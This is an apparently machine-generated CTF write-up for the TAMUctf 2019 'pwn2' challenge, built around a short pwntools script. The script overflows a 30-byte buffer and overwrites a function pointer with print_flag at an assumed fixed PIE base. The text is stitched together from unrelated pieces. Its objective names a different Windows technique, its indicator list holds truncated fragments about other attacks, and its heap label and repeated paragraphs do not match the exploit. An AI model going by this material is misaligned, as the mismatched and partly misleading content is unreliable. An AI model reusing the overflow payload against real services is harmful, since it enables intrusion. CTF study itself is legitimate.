# CTF Pwn - Advanced Techniques - PIE Bypass via Consistent glibc Load Base 0x56555000 (TAMUctf 2019)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EF370FFDC12DE5F6`
> Repository: ljagiello/ctf-skills
> Original path: ctf-pwn/advanced.md
> Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/advanced.md#use-after-free-uaf-exploitation
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(pwn2): PIE-enabled 32-bit ELF with no leak primitive. A function pointer on the stack is called after strcpying user input into a 30-byte buffer; overwriting the pointer lets us pick any code target — but the randomised base normally blocks picking print_flag. Observation: on the challenge runtime (and many default glibc configurations for i386 PIE binaries), the loader places the executable at the fixed base 0x56555000 across runs. That makes PIE effectively a known-offset: print_flag = 0x56555000 + 0x6dc, reachable without any leak.

## Concept

(pwn2): PIE-enabled 32-bit ELF with no leak primitive. A function pointer on the stack is called after strcpying user input into a 30-byte buffer; overwriting the pointer lets us pick any code target — but the randomised base normally blocks picking print_flag. Observation: on the challenge runtime (and many default glibc configurations for i386 PIE binaries), the loader places the executable at the fixed base 0x56555000 across runs. That makes PIE effectively a known-offset: print_flag = 0x56555000 + 0x6dc, reachable without any leak.

## Objective

Apply the documented RtlCaptureContext Deterministic Windows Stack Leak (Insomnihack 2017) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently reproduced or executed in a challenge environment.

## Indicators

- Menu create/delete/view where free() doesn't NULL pointer.
- Use-After-Free (UAF) Exploitation
- Forge Elf64_Sym and Elf64_Rela structures to trick the dynamic linker into resolving an arbitrary function (e.g., system) at the next PLT call. Bypasses ASLR without any libc leak.
- ret2dlresolve
- The shellcode slot is only 9 bytes — too small for a full read/write. Write a 7-byte test BYTE PTR [rip+0x2], imm8 followed by a 2-byte je 0 (infinite loop on zero flag). Read the
- 9-Byte test+je Timing Leak (hxp 2018)
- Need a stack leak on Windows with ASLR but no format string. ntdll!RtlCaptureContext(&ctx) writes the current register set (including Rsp) into a user-supplied CONTEXT struct. Call
- RtlCaptureContext Deterministic Windows Stack Leak (Insomnihack 2017)
- Challenge writes exactly six 8-byte IEEE 754 doubles into a buffer and then computes (d1 + d2 + d3 + d4 + d5 + d6) / 6 — the result is executed. Force every summand to have exponen
- IEEE 754 Double-as-Shellcode via Exponent Fixing (Kaspersky 2018)
- (pwn2): PIE-enabled 32-bit ELF with no leak primitive. A function pointer on the stack is called after strcpying user input into a 30-byte buffer; overwriting the pointer lets us p
- PIE Bypass via Consistent glibc Load Base 0x56555000 (TAMUctf 2019)

## Tools

python, pwntools, gdb

## Phases

### analysis: Recognize PIE Bypass via Consistent glibc Load Base 0x56555000 (TAMUctf 2019)

(pwn2): PIE-enabled 32-bit ELF with no leak primitive. A function pointer on the stack is called after strcpying user input into a 30-byte buffer; overwriting the pointer lets us pick any code target — but the randomised base normally blocks picking print_flag. Observation: on the challenge runtime (and many default glibc configurations for i386 PIE binaries), the loader places the executable at the fixed base 0x56555000 across runs. That makes PIE effectively a known-offset: print_flag = 0x56555000 + 0x6dc, reachable without any leak.

### exploitation: PIE Bypass via Consistent glibc Load Base 0x56555000 (TAMUctf 2019)

Apply the documented pie bypass via consistent glibc load base 0x56555000 (tamuctf 2019) technique with challenge-specific parameters and inspect the result.

```python
# `gdb -q ./pwn2` -> `info proc mappings`
# 0x56555000 0x56556000 0x1000    0x0 ./pwn2
# 0x56556000 0x56557000 0x1000    0x0 ./pwn2
# print_flag symbol offset: 0x6dc

from pwn import *

PIE_BASE = 0x56555000
print_flag = PIE_BASE + 0x6dc

payload  = cyclic(30)           # buffer(30) -> reaches the fn pointer slot
payload += p32(print_flag)      # overwrite var_C called after strcmp
io = remote('pwn.tamuctf.com', 4322)
io.sendline(payload)
io.interactive()
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-pwn/advanced.md`
- Commit: `b616f89fcc3ffe8a40fbb086429a3db2a3df0b32`
- URL: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/advanced.md#use-after-free-uaf-exploitation
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/advanced.md
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/advanced.md#ret2dlresolve
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/advanced.md#9-byte-testje-timing-leak-hxp-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/advanced.md#rtlcapturecontext-deterministic-windows-stack-leak-insomnihack-2017
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/advanced.md#ieee-754-double-as-shellcode-via-exponent-fixing-kaspersky-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/advanced.md#pie-bypass-via-consistent-glibc-load-base-0x56555000-tamuctf-2019

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
